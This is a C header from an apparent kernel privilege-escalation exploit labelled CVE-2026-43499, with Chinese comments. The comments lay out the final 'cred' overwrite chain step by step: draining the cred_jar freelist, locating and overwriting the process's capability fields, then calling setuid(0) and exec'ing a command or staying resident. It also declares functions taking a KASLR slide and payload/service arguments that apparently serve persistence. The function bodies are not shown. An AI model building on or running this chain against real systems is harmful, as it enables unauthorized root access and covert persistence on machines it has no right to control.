/*
 * gl_cred.h — 提权变现链（CVE-2026-43499 的最后一步）
 *
 * 流程（每一步都有实测出处，见 skills/references/03-chain.md）：
 *   ① 泄漏排空 cred_jar freelist（Δ 恒为 0xC0 即进入顺序分配区）
 *   ② 再泄漏一次得 H_last，紧接 prctl(PR_SET_KEEPCAPS) 重分配本进程 cred
 *   ③ 候选扫描：活跃 cred ≈ H_last ± k*0xC0，写 cap_effective 并**读回**判定
 *   ④ 命中后立刻补写 cap_permitted / cap_inheritable（**必须在身份变更之前**）
 *   ⑤ 清 LD_PRELOAD → setgroups(∅) → setgid(0) → setuid(0) → exec / 驻留
 */
#ifndef GL_CRED_H
#define GL_CRED_H

/* 执行完整变现链。
 * slide: KASLR slide。
 * cmd_argc/cmd_argv: 拿到 root 后要 exec 的命令（argv[0] 起）；为 0/NULL 则驻留。
 * 返回：0 成功（若 exec 则永不返回）；1 失败。 */
int gl_cred_root(unsigned long slide, int cmd_argc, char **cmd_argv);
void gl_anchor_enable(const char *pay, const char *svc);
int  gl_anchor(const char *pay, const char *target, const char *svc);

/* 读本进程的 CapEff（十六进制值）。供脚本/诊断做判据。 */
unsigned long gl_cred_capeff(void);

#endif /* GL_CRED_H */
